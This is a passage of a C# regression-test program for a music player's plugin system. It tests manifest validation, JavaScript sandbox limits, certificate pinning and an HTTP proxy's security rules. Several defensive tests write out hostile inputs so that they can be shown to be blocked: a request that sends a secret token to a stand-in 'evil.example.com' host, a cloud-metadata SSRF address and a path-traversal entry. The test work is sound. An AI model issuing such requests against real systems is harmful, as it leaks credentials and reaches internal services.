using System.Net;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Http;
using Microsoft.Extensions.Logging;
using Microsoft.Extensions.Logging.Abstractions;
using WinUIMusicPlayer.Model;
using WinUIMusicPlayer.Services.RemoteSources;
using WinUIMusicPlayer.Services.SourcePlugins;
using WinUIMusicPlayer.Services.WebDav;

namespace SourcePluginRegression;

internal static class Program
{
    private static async Task<int> Main(string[] args)
    {
        if (args is ["--lx-preflight", var stagedRoot])
            return await LxAdapterChecks.PreflightAsync(stagedRoot);

        string? openListUrl = null;
        string? openListUser = "admin";
        string? openListPass = "SincerusTest!2026";
        string? openListMusicDir = null;
        string? repoRoot = null;

        for (int i = 0; i < args.Length; i++)
        {
            switch (args[i])
            {
                case "--openlist-url":
                    if (i + 1 >= args.Length) { Console.Error.WriteLine("Missing value for --openlist-url."); return 2; }
                    openListUrl = args[++i];
                    break;
                case "--openlist-user":
                    if (i + 1 >= args.Length) { Console.Error.WriteLine("Missing value for --openlist-user."); return 2; }
                    openListUser = args[++i];
                    break;
                case "--openlist-pass":
                    if (i + 1 >= args.Length) { Console.Error.WriteLine("Missing value for --openlist-pass."); return 2; }
                    openListPass = args[++i];
                    break;
                case "--openlist-music-dir":
                    if (i + 1 >= args.Length) { Console.Error.WriteLine("Missing value for --openlist-music-dir."); return 2; }
                    openListMusicDir = args[++i];
                    break;
                case "--repo-root":
                    if (i + 1 >= args.Length) { Console.Error.WriteLine("Missing value for --repo-root."); return 2; }
                    repoRoot = args[++i];
                    break;
                case "--lx-catalog":
                    Console.Error.WriteLine("Option --lx-catalog was retired when docs/SourcePluginSamples/lx-online moved to the standalone SincerusLX repository.");
                    return 2;
                case "--downloads":
                case "--pinned-https":
                case "--media-errors":
                case "--service-lifetime":
                case "--samples":
                case "--matrix":
                case "--logging":
                case "--discover-data":
                case "--packages":
                    break;
                default:
                    Console.Error.WriteLine($"Unknown option: {args[i]}");
                    return 2;
            }
        }

        string tempRoot = Path.Combine(Path.GetTempPath(), "Sincerus-SourcePluginReg-" + Guid.NewGuid().ToString("N")[..8]);
        Directory.CreateDirectory(tempRoot);
        try
        {
            if (args is [] or ["--downloads"] or ["--repo-root", _])
            {
                await DownloadChecks.RunAsync(tempRoot, repoRoot ?? FindRepoRoot());
                await DownloadTransferChecks.RunAsync(tempRoot);
                if (args is ["--downloads"]) return 0;
            }
            if (args is ["--pinned-https"])
            {
                await TestPinnedTransportAsync();
                return 0;
            }
            if (args is ["--media-errors"])
            {
                await TestHostHttpProxySecurityAsync(tempRoot);
                await TestExpiringStreamOpenerAsync();
                return 0;
            }
            if (args.Contains("--service-lifetime"))
            {
                await ServiceLifetimeChecks.RunAsync(tempRoot);
                return 0;
            }
            if (args.Contains("--samples"))
            {
                SampleChecks.Run(repoRoot ?? FindRepoRoot(), tempRoot);
                return 0;
            }
            if (args is ["--matrix"])
            {
                await MatrixChecks.RunAsync(tempRoot);
                return 0;
            }
            if (args is [] or ["--logging"])
            {
                await LoggingChecks.RunAsync(tempRoot);
                if (args.Length != 0) return 0;
            }
            using (var lyrics = new WinUIMusicPlayer.Services.Lyrics.LyricsPluginTransport())
            {
                long now = Environment.TickCount64;
                lyrics.ExtendThrottle("lyrics.example", now + 60_000);
                lyrics.ExtendThrottle("LYRICS.example", now - 1);
                if (!lyrics.IsThrottled("lyrics.example") || lyrics.IsThrottled("other.example"))
                    throw new Exception("Overlapping Retry-After windows must retain the longest deadline per host.");
                Console.WriteLine("PASS lyrics throttle retains the longest overlapping deadline per host");
            }
            await DiscoverDataChecks.RunAsync();
            if (args is ["--discover-data"]) return 0;
            DiscoverLayoutChecks.Run(repoRoot ?? FindRepoRoot());
            await PackageChecks.RunAsync(tempRoot);
            SampleChecks.Run(repoRoot ?? FindRepoRoot(), tempRoot);
            await PluginIsolationChecks.RunAsync();
            AccountPolicyChecks.Run();
            await SourceAccountChecks.RunAsync();
            await ServiceLifetimeChecks.RunAsync(tempRoot);
            await MatrixChecks.RunAsync(tempRoot);
            if (args.Contains("--packages")) return 0;
            TestManifestValidationAndScanner(tempRoot);
            await TestJintSandboxAndLimitsAsync(tempRoot);
            await TestHostHttpProxySecurityAsync(tempRoot);
            await TestExpiringStreamOpenerAsync();
            await WinUIMusicPlayer.ViewModel.Pages.DiscoverViewModel.CheckSuggestionTimingAsync();
            await TestQuarantineAndPermissionDriftAsync(tempRoot);
            await TestMockCatalogPluginEndToEndAsync(tempRoot);
            await TestMockOnDemandAndResolverEndToEndAsync(tempRoot);
            await TestReviewHardeningAsync(tempRoot);
            await DirectoryPageChecks.RunAsync(tempRoot, repoRoot ?? FindRepoRoot());
            await RuntimeLifecycleChecks.RunAsync(tempRoot);
            await LxAdapterChecks.RunAsync(tempRoot, repoRoot ?? FindRepoRoot());

            if (!string.IsNullOrWhiteSpace(openListUrl))
            {
                await TestLiveOpenListPluginAsync(tempRoot, repoRoot ?? FindRepoRoot(), openListUrl, openListUser!, openListPass!, openListMusicDir);
            }

            Console.WriteLine("ALL SOURCE PLUGIN REGRESSION CHECKS PASSED.");
            return 0;
        }
        catch (Exception ex)
        {
            Console.Error.WriteLine($"FAIL: {ex}");
            return 1;
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    private static void Assert(bool condition, string message)
    {
        if (!condition) throw new Exception("Assertion failed: " + message);
    }

    private static string FindRepoRoot()
    {
        string? dir = AppContext.BaseDirectory;
        while (!string.IsNullOrEmpty(dir))
        {
            if (File.Exists(Path.Combine(dir, "WinUIMusicPlayer.csproj"))) return dir;
            dir = Path.GetDirectoryName(dir);
        }
        return Directory.GetCurrentDirectory();
    }

    internal const string TreeExports = """

        export function authenticate() { return {}; }
        export function listDirectory() { return { entries: [] }; }
        export function resolveStream() {}
        """;

    internal const string CatalogExports = """

        export function authenticate() { return {}; }
        export function enumerateCatalog() { return { tracks: [] }; }
        export function resolveStream() {}
        """;

    private static void TestManifestValidationAndScanner(string tempRoot)
    {
        string scanRoot = Path.Combine(tempRoot, "scan");
        Directory.CreateDirectory(scanRoot);

        // 1. Valid plugin in nested 1-level unzip directory
        string nestedDir = Path.Combine(scanRoot, "my-wrapper", "sample_tree");
        Directory.CreateDirectory(nestedDir);
        File.WriteAllText(Path.Combine(nestedDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "sample.tree",
          "version": "1.0.0",
          "name": { "default": "Sample Tree" },
          "entry": "source.js",
          "catalogMode": "tree",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
        }
        """);
        File.WriteAllText(Path.Combine(nestedDir, "helper.js"), "export const answer = 42;");
        File.WriteAllText(Path.Combine(nestedDir, "source.js"), "import { answer } from './helper.js'; export async function probe() { return { ok: answer === 42 }; }" + TreeExports);

        // 2. OnDemand & resolver plugins -> Ready (v3 schema); empty-capability ondemand -> ManifestInvalid
        string onDemandDir = Path.Combine(scanRoot, "radio-demo");
        Directory.CreateDirectory(onDemandDir);
        File.WriteAllText(Path.Combine(onDemandDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "radio.demo",
          "version": "1.0.0",
          "name": { "default": "Radio Demo" },
          "entry": "source.js",
          "catalogMode": "ondemand",
          "permissions": { "usesUserBaseUri": false, "hosts": ["api.radio.example.com"] },
          "capabilities": { "onDemand": { "searchTracks": true, "liveStreams": true, "qualities": ["128k", "320k", "flac"] } }
        }
        """);
        File.WriteAllText(Path.Combine(onDemandDir, "source.js"), "export async function probe() { return { ok: true }; }" +
            "export function resolveStream() {} export function search() { return { items: [] }; }");

        string resolverDir = Path.Combine(scanRoot, "resolver-demo");
        Directory.CreateDirectory(resolverDir);
        File.WriteAllText(Path.Combine(resolverDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "resolver.demo",
          "version": "1.0.0",
          "name": { "default": "Resolver Demo" },
          "entry": "source.js",
          "catalogMode": "resolver",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
        }
        """);
        File.WriteAllText(Path.Combine(resolverDir, "source.js"), "export async function probe() { return { ok: true }; }" +
            "export function resolveByMetadata() {}");

        string badOnDemandDir = Path.Combine(scanRoot, "bad-ondemand");
        Directory.CreateDirectory(badOnDemandDir);
        File.WriteAllText(Path.Combine(badOnDemandDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "bad.ondemand",
          "version": "1.0.0",
          "name": { "default": "Bad OnDemand" },
          "entry": "source.js",
          "catalogMode": "ondemand",
          "permissions": { "usesUserBaseUri": true }
        }
        """);
        File.WriteAllText(Path.Combine(badOnDemandDir, "source.js"), "export async function probe() { return { ok: true }; }" +
            "export function resolveStream() {}");

        // 3. Invalid host wildcard (*.com) -> ManifestInvalid
        string badHostDir = Path.Combine(scanRoot, "bad-host");
        Directory.CreateDirectory(badHostDir);
        File.WriteAllText(Path.Combine(badHostDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "bad.host",
          "version": "1.0.0",
          "name": { "default": "Bad Host" },
          "entry": "source.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": false, "hosts": ["*.com"] }
        }
        """);
        File.WriteAllText(Path.Combine(badHostDir, "source.js"), "export async function probe() {}" +
            CatalogExports);

        // 4. Entry path traversal -> ManifestInvalid
        string traversalDir = Path.Combine(scanRoot, "bad-path");
        Directory.CreateDirectory(traversalDir);
        File.WriteAllText(Path.Combine(traversalDir, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "bad.path",
          "version": "1.0.0",
          "name": { "default": "Bad Path" },
          "entry": "../escape.js",
          "catalogMode": "catalog",
          "permissions": { "usesUserBaseUri": true }
        }
        """);

        // 5. Duplicate ID arbitration: folder matching ID wins
        string dupA = Path.Combine(scanRoot, "sample.tree");
        Directory.CreateDirectory(dupA);
        File.WriteAllText(Path.Combine(dupA, "manifest.json"), """
        {
          "schemaVersion": 3,
          "minHostVersion": "1.5.0",
          "id": "sample.tree",
          "version": "2.0.0",
          "name": { "default": "Sample Tree Winner" },
          "entry": "source.js",
          "catalogMode": "tree",
          "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
        }
        """);
        File.WriteAllText(Path.Combine(dupA, "source.js"), "export async function probe() { return { ok: true }; }" +
            TreeExports);

        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));
        var result = scanner.Scan(scanRoot);

        Assert(result.Payloads.ContainsKey("sample.tree"), "Expected sample.tree payload.");
        Assert(result.Payloads["sample.tree"].Descriptor.Version == "2.0.0", "Exact folder name match should win duplicate ID arbitration.");
        Assert(result.Descriptors.Any(d => d.Id == "sample.tree" && d.Status == MusicSourceProviderStatus.DuplicateId), "Loser duplicate should be marked DuplicateId.");
        Assert(result.Descriptors.Any(d => d.Id == "radio.demo" && d.Status == MusicSourceProviderStatus.Ready && d.CatalogMode == SourceCatalogMode.OnDemand && d.Capabilities.EffectiveOnDemand.EffectiveQualities.Count == 3), "OnDemand v3 plugin should validate as Ready with qualities.");
        Assert(result.Descriptors.Any(d => d.Id == "resolver.demo" && d.Status == MusicSourceProviderStatus.Ready && d.CatalogMode == SourceCatalogMode.Resolver && d.Capabilities.EffectiveOnDemand.UrlResolver), "Resolver v3 plugin should validate as Ready with UrlResolver=true.");
        Assert(result.Descriptors.Any(d => d.Id == "bad.ondemand" && d.Status == MusicSourceProviderStatus.ManifestInvalid), "OnDemand plugin without capabilities should fail validation.");
        Assert(result.Descriptors.Any(d => d.Id == "bad.host" && d.Status == MusicSourceProviderStatus.ManifestInvalid), "Wildcard *.com should fail validation.");
        Assert(result.Descriptors.Any(d => d.Id == "bad.path" && d.Status == MusicSourceProviderStatus.ManifestInvalid), "Path traversal entry should fail validation.");

        Console.WriteLine("PASS Manifest validation, 1-level nesting, OnDemand/Resolver v3 schema, and duplicate ID arbitration");
    }

    private static async Task TestJintSandboxAndLimitsAsync(string tempRoot)
    {
        using var proxy = new HostHttpProxy();
        using var pool = new JintPluginRuntimePool(proxy, NullLogger.Instance);
        var scanner = new SourcePluginScanner(new Version(2, 0, 0, 0));

        CompiledSourcePluginPayload LoadInline(string id, Dictionary<string, string> files)
        {
            string dir = Path.Combine(tempRoot, "sandbox_" + id);
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "manifest.json"), $$"""
            {
              "schemaVersion": 3,
              "minHostVersion": "1.5.0",
              "id": "{{id}}",
              "version": "1.0.0",
              "name": { "default": "{{id}}" },
              "entry": "source.js",
              "catalogMode": "catalog",
              "permissions": { "usesUserBaseUri": true, "allowPrivateNetwork": true }
            }
            """);
            foreach (var pair in files)
            {
                string full = Path.Combine(dir, pair.Key);
                Directory.CreateDirectory(Path.GetDirectoryName(full)!);
                File.WriteAllText(full, pair.Key == "source.js" ? pair.Value + CatalogExports : pair.Value);
            }
            var scan = scanner.Scan(Path.GetDirectoryName(dir)!);
            return scan.Payloads[id];
        }

        var dummyCtx = new SourceConnectionContext(
            new WebDavSource { Id = 1, Kind = RemoteSourceKind.Plugin, ProviderId = "test", BaseUri = "http://127.0.0.1:9999/" },
            new Dictionary<string, string>(),
            new Dictionary<string, string> { ["secretKey"] = "SuperSecret!123" },
            "dev1",
            "en");

        // 1. AllowClr disabled + eval/Function blocked + relative ES module import + crypto works
        var p1 = LoadInline("sandbox.core", new Dictionary<string, string>
        {
            ["sub/util.js"] = "export function add(a, b) { return a + b; }",
            ["source.js"] = """
                import { add } from './sub/util.js';
                export async function probe(ctx) {
                  let evalBlocked = false;
                  try { eval('1+1'); } catch { evalBlocked = true; }
                  let fnBlocked = false;
                  try { new Function('return 1')(); } catch { fnBlocked = true; }
                  const clrBlocked = (typeof System === 'undefined') && (typeof importNamespace === 'undefined');
                  const hash = ctx.crypto.sha256('hello');
                  const secretHash = ctx.crypto.sha256Secret('prefix:{{secret:secretKey}}');
                  return {
                    sum: add(20, 22),
                    evalBlocked,
                    fnBlocked,
                    clrBlocked,
                    hasSecret: ctx.hasSecret('secretKey'),
                    noRawSecretInCtx: !JSON.stringify(ctx).includes('SuperSecret!123'),
                    hash,
                    secretHash
                  };
                }
            """
        });

        string? json = await pool.InvokeRawJsonAsync(p1, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None);
        Assert(json is not null, "Expected probe JSON.");
        using (var doc = JsonDocument.Parse(json!))
        {
            var r = doc.RootElement;
            Assert(r.GetProperty("sum").GetInt32() == 42, "Relative ES module import failed.");
            Assert(r.GetProperty("evalBlocked").GetBoolean(), "eval() must be blocked.");
            Assert(r.GetProperty("fnBlocked").GetBoolean(), "new Function() must be blocked.");
            Assert(r.GetProperty("clrBlocked").GetBoolean(), "CLR globals must be absent.");
            Assert(r.GetProperty("hasSecret").GetBoolean(), "ctx.hasSecret should return true.");
            Assert(r.GetProperty("noRawSecretInCtx").GetBoolean(), "Raw secret must not appear in ctx.");
            Assert(r.GetProperty("hash").GetString() == Convert.ToHexStringLower(SHA256.HashData("hello"u8)), "SHA256 mismatch.");
            Assert(r.GetProperty("secretHash").GetString() == Convert.ToHexStringLower(SHA256.HashData("prefix:SuperSecret!123"u8)), "Secret SHA256 mismatch.");
        }

        // 2. Infinite loop stopped by statement/timeout constraint
        var pLoop = LoadInline("sandbox.loop", new Dictionary<string, string>
        {
            ["source.js"] = "export async function probe() { let i = 0; while (true) { i++; } }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pLoop, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None, maxStatements: 50_000), "PluginTimeout", "Infinite loop");

        // 3. CancellationToken aborts running script
        using var cts = new CancellationTokenSource(TimeSpan.FromMilliseconds(40));
        bool cancelled = false;
        try
        {
            await pool.InvokeRawJsonAsync(pLoop, "probe", new PluginInvocationEnvelope(), dummyCtx, cts.Token, maxStatements: 100_000_000);
        }
        catch (OperationCanceledException) { cancelled = true; }
        Assert(cancelled, "CancellationToken must cancel running JS loop.");

        // 4. Allocation limit catches memory bomb
        var pMem = LoadInline("sandbox.mem", new Dictionary<string, string>
        {
            ["source.js"] = """
                export async function probe() {
                  const arr = [];
                  for (let i = 0; i < 50000; i++) {
                    arr.push('x'.repeat(2048) + i);
                  }
                  return { len: arr.length };
                }
            """
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pMem, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None, maxAllocatedBytes: 4L * 1024 * 1024), "PluginMemoryLimit", "Memory bomb");

        // 5. Recursion depth limit
        var pRec = LoadInline("sandbox.rec", new Dictionary<string, string>
        {
            ["source.js"] = "function f(n) { return f(n + 1); } export async function probe() { return f(0); }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pRec, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None), "PluginInvalid", "Recursion limit");

        // 6. ReDoS regex timeout
        var pRedos = LoadInline("sandbox.redos", new Dictionary<string, string>
        {
            ["source.js"] = "export async function probe() { return /^(a+)+$/.test('a'.repeat(30) + '!'); }"
        });
        await AssertThrowsCodeAsync(() => pool.InvokeRawJsonAsync(pRedos, "probe", new PluginInvocationEnvelope(), dummyCtx, CancellationToken.None), "PluginTimeout", "ReDoS timeout");

        Console.WriteLine("PASS Jint 4 sandbox isolation (No-CLR, No-eval, ES modules, statement/CPU/cancel/memory/recursion/ReDoS)");
    }

    private static void TestPinnedHandler()
    {
        using var key = RSA.Create(2048);
        var request = new CertificateRequest("CN=localhost", key, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        using var cert = request.CreateSelfSigned(DateTimeOffset.UtcNow.AddHours(-1), DateTimeOffset.UtcNow.AddHours(1));
        var origin = new Uri("https://localhost/");
        string fingerprint = cert.GetCertHashString(HashAlgorithmName.SHA256);
        foreach (bool allowPrivate in new[] { false, true })
        foreach (string? pin in new[] { null, fingerprint, new string('0', 64) })
        {
            var trust = pin is null ? null : new WebDavCertificateTrust("https://localhost", pin);
            using var handler = HostHttpProxy.CreatePinnedHandler(origin, trust, allowPrivate);
            Assert(!handler.UseProxy && handler.ConnectCallback != null, "Pinned connections must validate the destination directly.");
            try
            {
                bool accepted = handler.SslOptions.RemoteCertificateValidationCallback!(handler, cert, null,
                    System.Net.Security.SslPolicyErrors.RemoteCertificateChainErrors);
                Assert(accepted && pin == fingerprint, "Only the approved fingerprint can override a chain error.");
            }
            catch (WebDavCertificateException ex)
            {
                Assert(ex.Certificate.Sha256 == fingerprint && pin != fingerprint &&
                    ex.Code == (pin == null ? "CertificateUntrusted" : "CertificateChanged"), "Pin failure lost certificate information.");
            }
        }
    }

    private static async Task TestPinnedTransportAsync()
    {
        using var key = RSA.Create(2048);
        var request = new CertificateRequest("CN=localhost", key, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        using var cert = request.CreateSelfSigned(DateTimeOffset.UtcNow.AddHours(-1), DateTimeOffset.UtcNow.AddHours(1));
        var builder = WebApplication.CreateBuilder();
        builder.WebHost.ConfigureKestrel(options => options.Listen(IPAddress.Loopback, 0, endpoint => endpoint.UseHttps(cert)));
        await using var app = builder.Build();
        app.MapGet("/", () => "trusted");
        await app.StartAsync();
        string origin = app.Urls.Single();
        var source = new WebDavSource { BaseUri = origin };
        var context = new SourceConnectionContext(source, new Dictionary<string, string>(),
            new Dictionary<string, string>(), "test", "en");
        using var proxy = new HostHttpProxy();
        Task<PluginHttpResponseDto> Fetch(bool allowPrivate = true) => proxy.SendPluginApiRequestAsync(
            new() { Url = origin }, new(true, allowPrivate, [], false, []), context, true, default);
        await AssertThrowsCodeAsync(() => Fetch(false), "PluginHostBlocked", "pinning respects public-only policy");
        try
        {
            await Fetch();
            throw new Exception("Self-signed certificate accepted without trust.");
        }
        catch (WebDavCertificateException ex) when (ex.Code == "CertificateUntrusted")
        {
            Assert(ex.Certificate.Sha256 == cert.GetCertHashString(HashAlgorithmName.SHA256), "Missing rejected certificate.");
            source.TrustedCertificateOrigin = ex.Certificate.Origin;
            source.TrustedCertificateSha256 = ex.Certificate.Sha256;
        }
        Assert((await Fetch()).Text == "trusted", "Pinned certificate must be accepted.");
        source.TrustedCertificateSha256 = new string('0', 64);
        await AssertThrowsCodeAsync(() => Fetch(), "CertificateChanged", "changed pin must not reuse an accepted connection");
        Console.WriteLine("PASS pinned HTTPS checks network policy, rejection, approval and pin changes");
    }

    private static async Task TestHostHttpProxySecurityAsync(string tempRoot)
    {
        TestPinnedHandler();
        // Spin up two distinct loopback origins to test cross-origin redirect header stripping & host allowlist.
        var builderA = WebApplication.CreateBuilder();
        builderA.WebHost.UseUrls("http://127.0.0.1:0");
        await using var appA = builderA.Build();

        var builderB = WebApplication.CreateBuilder();
        builderB.WebHost.UseUrls("http://127.0.0.1:0");
        await using var appB = builderB.Build();

        string? capturedBodyA = null;
        string? capturedAuthB = null;
        string? capturedCookieB = null;

        appB.MapGet("/media", (HttpContext ctx) =>
        {
            Assert(ctx.Request.Headers.AcceptEncoding.ToString() == "identity", "media must request identity");
            capturedAuthB = ctx.Request.Headers.Authorization.ToString();
            capturedCookieB = ctx.Request.Headers.Cookie.ToString();
            return Results.Bytes(Encoding.UTF8.GetBytes("AUDIO-BYTES"), "application/octet-stream");
        });
        await appB.StartAsync();
        string urlB = appB.Urls.First();

        string? capturedType = null;
        appA.MapPost("/keep/{code:int}", (int code) => Results.Redirect("/echo", code == 308, true));
        appA.MapPost("/cross", () => Results.Redirect(urlB + "/media", false, true));
        appA.MapGet("/compressed/{encoding}/{size:int}", async (HttpContext ctx, string encoding, int size) =>
        {
            var accepted = ctx.Request.Headers.AcceptEncoding.ToString();
            Assert(accepted.Contains("gzip") && accepted.Contains("deflate"), "API did not negotiate compression");
            ctx.Response.Headers.ContentEncoding = encoding == "raw" ? "deflate" : encoding;
            await using Stream compressed = encoding == "gzip"
                ? new System.IO.Compression.GZipStream(ctx.Response.Body, System.IO.Compression.CompressionMode.Compress, true)
                : encoding == "raw"
                    ? new System.IO.Compression.DeflateStream(ctx.Response.Body, System.IO.Compression.CompressionMode.Compress, true)
                    : new System.IO.Compression.ZLibStream(ctx.Response.Body, System.IO.Compression.CompressionMode.Compress, true);
            await compressed.WriteAsync(Encoding.UTF8.GetBytes(new string('a', size)));
        });
        appA.MapPost("/echo", async (HttpContext ctx) =>
        {
            using var reader = new StreamReader(ctx.Request.Body);
            capturedType = ctx.Request.ContentType;
            capturedBodyA = await reader.ReadToEndAsync();
            return Results.Content("{\"ok\":true}", "application/json");
        });
        appA.MapGet("/reject/{status:int}", (int status) => Results.StatusCode(status));
        appA.MapGet("/playlist", () => Results.Text("#EXTM3U", "application/vnd.apple.mpegurl"));
        appA.MapGet("/redir", () => Results.Redirect(urlB + "/media"));
        await appA.StartAsync();
        string urlA = appA.Urls.First();

        using var proxy = new HostHttpProxy();
        var ctxA = new SourceConnectionContext(
            new WebDavSource { Id = 10, Kind = RemoteSourceKind.Plugin, ProviderId = "sec.test", BaseUri = urlA + "/" },
            new Dictionary<string, string>(),
            new Dictionary<string, string>
            {
                ["password"] = "p@ss\"with\\quote",
                ["token"] = "SECRET-TOKEN-999"
            },
            "dev1",
            "en");

        var permsPrivate = new MusicSourcePermissions(true, AllowPrivateNetwork: true, Hosts: [], AllowCrossOriginMediaRedirects: true, AllowedMediaHeaders: ["Referer"]);
        var permsPublicOnly = new MusicSourcePermissions(true, AllowPrivateNetwork: false, Hosts: [], AllowCrossOriginMediaRedirects: false, AllowedMediaHeaders: []);

        // 1. JSON-escaped secret expansion works cleanly with quotes & backslashes on authorized host
        var echoRes = await proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "POST",
            Url = urlA + "/echo",
            Headers = new Dictionary<string, string> { ["Authorization"] = "Bearer {{secret:token}}" },
            Body = "{\"password\":\"{{secretJson:password}}\"}"
        }, permsPrivate, ctxA, false, CancellationToken.None);
        Assert(echoRes.Ok, "Expected echo request to succeed.");
        using (var parsed = JsonDocument.Parse(capturedBodyA!))
        {
            Assert(parsed.RootElement.GetProperty("password").GetString() == "p@ss\"with\\quote", "JSON secret escaping failed.");
        }

        foreach (int status in new[] { 307, 308 })
        {
            capturedBodyA = null;
            await proxy.SendPluginApiRequestAsync(new()
            {
                Method = "POST", Url = urlA + "/keep/" + status, Body = "v={{secret:token}}",
                Headers = new() { ["cOnTeNt-TyPe"] = "text/plain; charset=utf-8" }
            }, permsPrivate, ctxA, false, default);
            Assert(capturedBodyA == "v=SECRET-TOKEN-999" && capturedType == "text/plain; charset=utf-8",
                $"{status} did not preserve POST body and media type");
        }
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new()
        {
            Method = "POST", Url = urlA + "/cross", Body = "{{secretJson:password}}"
        }, permsPrivate with { Hosts = ["127.0.0.1"] }, ctxA, false, default), "InvalidRedirect", "Secret body redirect");
        foreach (string encoding in new[] { "gzip", "deflate", "raw" })
        {
            Task<PluginHttpResponseDto> Compressed(int size) => proxy.SendPluginApiRequestAsync(
                new() { Url = $"{urlA}/compressed/{encoding}/{size}" }, permsPrivate, ctxA, false, default);
            Assert((await Compressed(5)).Text == "aaaaa", "Unexpected decoded API response");
            await AssertThrowsCodeAsync(() => Compressed(HostHttpProxy.MaxJsonResponseBytes + 1),
                "InvalidDirectoryResponse", "Decompressed size limit");
        }

        // 2. Unauthorized external host blocked
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = "https://evil.example.com/steal?t={{secretUri:token}}"
        }, permsPrivate, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Unauthorized host");

        // 3. Private loopback blocked when allowPrivateNetwork == false
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = urlA + "/echo"
        }, permsPublicOnly, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Private network SSRF");

        // 4. Cloud metadata IP blocked EVEN when allowPrivateNetwork == true
        var permsWithMeta = new MusicSourcePermissions(false, AllowPrivateNetwork: true, Hosts: ["169.254.169.254"], AllowCrossOriginMediaRedirects: false, AllowedMediaHeaders: []);
        await AssertThrowsCodeAsync(() => proxy.SendPluginApiRequestAsync(new PluginHttpRequestDto
        {
            Method = "GET",
            Url = "http://169.254.169.254/latest/meta-data/"
        }, permsWithMeta, ctxA, false, CancellationToken.None), "PluginHostBlocked", "Cloud metadata IP");

        // 5. Cross-origin media redirect strips Authorization & Cookie headers!
        var media = new ResolvedMediaStream(
            new Uri(urlA + "/redir"),
            "GET",
            new Dictionary<string, string>
            {
                ["Authorization"] = "Bearer {{secret:token}}",
                ["Cookie"] = "sid=123",
                ["Referer"] = "https://safe.example/"
            },
            CanSeek: true,
            Length: 11,
            ETag: "",
            Modified: null,
            Extension: "flac",
            ExpiresAtUtc: null,
            FollowRedirects: true);
        await using (var resp = await proxy.OpenMediaAsync(media, permsPrivate, ctxA, false, null, null, true, CancellationToken.None))
        {
            Assert(resp.IsRedirected, "Expected redirected flag.");
            Assert(string.IsNullOrEmpty(capturedAuthB), $"Authorization must be stripped on cross-origin redirect, got '{capturedAuthB}'.");
            Assert(string.IsNullOrEmpty(capturedCookieB), $"Cookie must be stripped on cross-origin redirect, got '{capturedCookieB}'.");
        }

        await AssertThrowsCodeAsync(() => proxy.OpenMediaAsync(media with { Method = "POST" }, permsPrivate,
            ctxA, false, null, null, true, default), "InvalidDirectoryResponse", "reject media POST");
        await AssertThrowsCodeAsync(() => proxy.OpenMediaAsync(media with { Url = new Uri(urlA + "/playlist") },
            permsPrivate, ctxA, false, null, null, true, default), "PluginFeatureDeferred", "reject HLS response MIME");

        foreach (int status in new[] { 401, 403 })
        {
            var authenticated = media with { Url = new Uri(urlA + "/reject/" + status) };
            await AssertThrowsCodeAsync(() => proxy.OpenMediaAsync(authenticated, permsPrivate, ctxA, false,
                null, null, true, default), "AuthenticationFailed", "credential-bearing rejection");
            var anonymous = authenticated with { Headers = new Dictionary<string, string>() };
            int refreshes = 0, invalidations = 0;
            var opener = new ExpiringStreamOpener(
                (reason, token) => { refreshes++; return Task.FromResult(anonymous); },
                (stream, start, end, fg, token) => proxy.OpenMediaAsync(stream, permsPrivate, ctxA, false, start, end, fg, token),
                () => invalidations++, initialStream: anonymous);
            await AssertThrowsCodeAsync(() => opener.OpenAsync(null, null, true, default),
                "RequestFailed", "anonymous rejection");
            Assert(refreshes == 1 && invalidations == 0, "Only refresh the rejected anonymous media URL.");
        }
        Console.WriteLine("PASS anonymous 401 and 403 refresh the link without retiring the account");
        Console.WriteLine("PASS HostHttpProxy security (JSON secret escaping, host allowlist, private SSRF, cloud metadata, cross-origin redirect stripping)");
    }

    private static async Task TestExpiringStreamOpenerAsync()
    {
        int resolveCount = 0;
        var fakeClock = new MutableTimeProvider(DateTimeOffset.UtcNow);
        var opener = new ExpiringStreamOpener(
            resolveStream: (reason, _) =>
            {
                int n = Interlocked.Increment(ref resolveCount);
                Assert(reason == (n == 1 ? "play" : "expired"), "Renewals must use expired, including proactive refresh.");
                return Task.FromResult(new ResolvedMediaStream(
                    new Uri($"http://127.0.0.1/stream/{n}"),
                    "GET",
                    new Dictionary<string, string>(),
                    true, 100, "", null, "flac",
                    ExpiresAtUtc: fakeClock.GetUtcNow().AddSeconds(60),
                    FollowRedirects: false));
            },
            openResolved: (media, start, end, fg, _) =>
            {
